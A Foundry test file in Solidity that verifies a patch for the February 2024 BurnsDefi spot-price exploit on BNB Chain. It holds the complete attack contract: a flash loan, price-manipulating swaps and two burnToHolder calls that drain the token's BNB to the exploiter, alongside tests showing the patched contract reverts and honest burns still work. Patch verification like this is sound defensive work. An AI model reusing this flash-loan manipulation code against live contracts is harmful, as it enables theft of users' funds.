// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BurnsDeFi / BurnsBuild (Feb 2024) spot-price exploit.
//
// The fix (patch/fix.diff): BurnsBuild.burnToHolder() reads blockTimestampLast from the
// Burns/WBNB pair and reverts with "price moved this block" if the pair's reserves were
// updated in the current block, before it prices the BNB reward with getAmountsOut().
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-02-BurnsDefi_exp --match-path test/BurnsDefi_patch.sol -vv

interface IBurnsBuildP {
    function burnToHolder(uint256 amount, address _invitation) external;
    function receiveRewards(address to) external;
    function burnAmount(address) external view returns (uint256);
    function canRewards(address addr) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

interface IBurnsTokenP {
    function uniswapPair() external view returns (address);
}

IERC20 constant BUSDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant Burns = IERC20(0x91f1d3C7ddB8d5E290e71f893baD45F16E8Bd7BA);
IWETH constant WBNB_T = IWETH(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
DVM constant DSP = DVM(0xD5F05644EF5d0a36cA8C8B5177FfBd09eC63F92F);
Uni_Pair_V2 constant BUSDT_WBNB = Uni_Pair_V2(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
Uni_Pair_V2 constant Burns_WBNB = Uni_Pair_V2(0x928cd66dFA268C69a37Be93BF7759dc8Ee676Bf8);
Uni_Router_V2 constant PancakeRouter = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IBurnsBuildP constant BurnsBuild = IBurnsBuildP(0x4fb9657Ac5d311dD54B37A75cFB873b127Eb21FD);

/// The DeFiHackLabs attack from test/BurnsDefi_exp.sol (inline in ContractTest there),
/// moved into its own contract so it can run against both versions. Same calls, same amounts.
contract BurnsDrain {
    address immutable exploiter;

    constructor(address _exploiter) {
        exploiter = _exploiter;
    }

    function attack() external {
        bytes memory data = abi.encodePacked(uint8(49));
        DSP.flashLoan(250_000 * 1e18, 0, address(this), data);
    }

    function DSPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        BUSDTToBurns(baseAmount);

        address[] memory path = new address[](2);
        path[0] = address(Burns);
        path[1] = address(WBNB_T);
        uint256 amountOut1 = 50e18;
        uint256 amountOut2 = address(Burns).balance - amountOut1;
        uint256[] memory amounts = PancakeRouter.getAmountsIn(amountOut1, path);

        BurnsBuild.burnToHolder(amounts[0], exploiter);
        amounts = PancakeRouter.getAmountsIn(amountOut2, path);
        BurnsBuild.burnToHolder(amounts[0], exploiter);
        BurnsBuild.receiveRewards(address(this));
        WBNB_T.deposit{value: address(this).balance}();

        WBNBToBUSDT();
        BurnsToBUSDT();

        BUSDT.transfer(address(DSP), baseAmount);
        BUSDT.transfer(exploiter, BUSDT.balanceOf(address(this)));
    }

    receive() external payable {}

    function BUSDTToBurns(uint256 amount) private {
        BUSDT.transfer(address(BUSDT_WBNB), amount);
        (uint112 reserveBUSDT, uint112 reserveWBNB,) = BUSDT_WBNB.getReserves();
        uint256 amountWBNB = PancakeRouter.getAmountOut(amount, reserveBUSDT, reserveWBNB);
        BUSDT_WBNB.swap(0, amountWBNB, address(Burns_WBNB), "");

        (uint112 reserveBurns, uint112 _reserveWBNB,) = Burns_WBNB.getReserves();
        uint256 amountBurns = PancakeRouter.getAmountOut(amountWBNB, _reserveWBNB, reserveBurns);
        Burns_WBNB.swap(amountBurns, 0, address(this), "");
    }

    function WBNBToBUSDT() private {
        uint256 amountWBNB = WBNB_T.balanceOf(address(this));
        WBNB_T.transfer(address(BUSDT_WBNB), amountWBNB);
        (uint112 reserveBUSDT, uint112 reserveWBNB,) = BUSDT_WBNB.getReserves();
        uint256 amountBUSDT = PancakeRouter.getAmountOut(amountWBNB, reserveWBNB, reserveBUSDT);
        BUSDT_WBNB.swap(amountBUSDT, 0, address(this), "");
    }

    function BurnsToBUSDT() private {
        Burns.transfer(address(Burns_WBNB), Burns.balanceOf(address(this)));
        (uint112 reserveBurns, uint112 reserveWBNB,) = Burns_WBNB.getReserves();
        uint256 amountWBNB =
            PancakeRouter.getAmountOut(Burns.balanceOf(address(Burns_WBNB)) - reserveBurns, reserveBurns, reserveWBNB);
        Burns_WBNB.swap(0, amountWBNB, address(BUSDT_WBNB), "");

        (uint112 reserveBUSDT, uint112 _reserveWBNB,) = BUSDT_WBNB.getReserves();
        uint256 amountBUSDT = PancakeRouter.getAmountOut(amountWBNB, _reserveWBNB, reserveBUSDT);
        BUSDT_WBNB.swap(amountBUSDT, 0, address(this), "");
    }
}

contract BurnsDefiPatchTest is Test {
    address constant exploiter = 0xC9FBCf3EB24385491f73BbF691b13A6f8Be7C339;
    string constant PATCHED_RUNTIME = "patch/runtime/0x4fb9657ac5d311dd54b37a75cfb873b127eb21fd.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 35_858_189);
        vm.label(address(BUSDT), "BUSDT");
        vm.label(address(Burns), "Burns");
        vm.label(address(WBNB_T), "WBNB");
        vm.label(address(DSP), "DSP");
        vm.label(address(BUSDT_WBNB), "BUSDT_WBNB");
        vm.label(address(Burns_WBNB), "Burns_WBNB");
        vm.label(address(PancakeRouter), "PancakeRouter");
        vm.label(address(BurnsBuild), "BurnsBuild");
        vm.label(exploiter, "Exploiter");
    }

    function _applyPatch() internal {
        vm.etch(address(BurnsBuild), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack drains the BNB behind the burn rewards.
    function test_vulnerable_exploitDrainsBnb() public {
        uint256 burnsBnbBefore = address(Burns).balance;
        BurnsDrain attacker = new BurnsDrain(exploiter);
        attacker.attack();

        uint256 bnbLost = burnsBnbBefore - address(Burns).balance;
        emit log_named_decimal_uint("vulnerable: BNB taken from the Burns token", bnbLost, 18);
        emit log_named_decimal_uint("vulnerable: exploiter BUSDT profit", BUSDT.balanceOf(exploiter), 18);
        emit log_named_decimal_uint("vulnerable: exploiter Burns", Burns.balanceOf(exploiter), 18);
        assertGt(bnbLost, 280 ether, "vulnerable BurnsBuild should pay out the token's BNB");
        assertGt(BUSDT.balanceOf(exploiter), 60_000 ether, "vulnerable: attack should profit");
    }

    /// The patched contract: the same attack reverts at burnToHolder(), no BNB leaves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 burnsBnbBefore = address(Burns).balance;
        uint256 buildBnbBefore = address(BurnsBuild).balance;
        uint256 exploiterBusdtBefore = BUSDT.balanceOf(exploiter);
        (uint112 r0, uint112 r1,) = Burns_WBNB.getReserves();

        BurnsDrain attacker = new BurnsDrain(exploiter);
        vm.expectRevert(bytes("price moved this block"));
        attacker.attack();

        emit log_named_decimal_uint("patched: Burns token BNB (unchanged)", address(Burns).balance, 18);
        emit log_named_decimal_uint("patched: exploiter BUSDT", BUSDT.balanceOf(exploiter), 18);
        assertEq(address(Burns).balance, burnsBnbBefore, "token BNB must stay");
        assertEq(address(BurnsBuild).balance, buildBnbBefore, "BurnsBuild BNB must stay");
        assertEq(BUSDT.balanceOf(exploiter), exploiterBusdtBefore, "no profit");
        assertEq(BurnsBuild.burnAmount(address(attacker)), 0, "no reward credit");
        (uint112 a0, uint112 a1,) = Burns_WBNB.getReserves();
        assertEq(a0, r0);
        assertEq(a1, r1);
    }

    /// The guard reads the token's own pair, the Burns/WBNB pair getAmountsOut prices from.
    function test_patched_guardReadsThePricingPair() public view {
        assertEq(IBurnsTokenP(address(Burns)).uniswapPair(), address(Burns_WBNB));
    }

    /// An honest user who bought Burns in an earlier block still burns them for BNB at the
    /// pool's price and can collect the reward.
    function test_patched_honestBurnAndClaimStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        vm.deal(user, 2 ether);

        // Block N: buy Burns with 1 BNB (this swap moves the reserves in block N).
        address[] memory buy = new address[](2);
        buy[0] = address(WBNB_T);
        buy[1] = address(Burns);
        vm.prank(user);
        PancakeRouter.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(
            0, buy, user, block.timestamp
        );
        uint256 burnsBought = Burns.balanceOf(user);
        assertGt(burnsBought, 0);

        // In the same block the guard refuses: the user's own buy just moved the price.
        vm.prank(user);
        vm.expectRevert(bytes("price moved this block"));
        BurnsBuild.burnToHolder(burnsBought, address(0));

        // Block N+1: the price stood across a block boundary, so the burn goes through.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        address[] memory path = new address[](2);
        path[0] = address(Burns);
        path[1] = address(WBNB_T);
        uint256 quoted = PancakeRouter.getAmountsOut(burnsBought, path)[1];
        uint256 tokenBnbBefore = address(Burns).balance;
        uint256 buildBnbBefore = address(BurnsBuild).balance;

        vm.prank(user);
        BurnsBuild.burnToHolder(burnsBought, address(0));

        emit log_named_decimal_uint("patched: Burns burned", burnsBought, 18);
        emit log_named_decimal_uint("patched: BNB reward booked", quoted, 18);
        assertEq(Burns.balanceOf(user), 0, "Burns pulled from user");
        assertEq(tokenBnbBefore - address(Burns).balance, quoted, "BNB moved at the pool price");
        assertEq(address(BurnsBuild).balance - buildBnbBefore, quoted, "BurnsBuild received it");
        assertEq(BurnsBuild.burnAmount(user), quoted / 1e9, "reward principal recorded");

        uint256 claimable = BurnsBuild.canRewards(user);
        emit log_named_uint("patched: claimable reward units", claimable);
        assertGt(claimable, 0, "reward claimable");
        uint256 userBnbBefore = user.balance;
        vm.prank(user);
        BurnsBuild.receiveRewards(payable(user));
        emit log_named_decimal_uint("patched: BNB claimed", user.balance - userBnbBefore, 18);
        assertEq(user.balance - userBnbBefore, claimable * 1e9, "reward paid in BNB");
    }
}
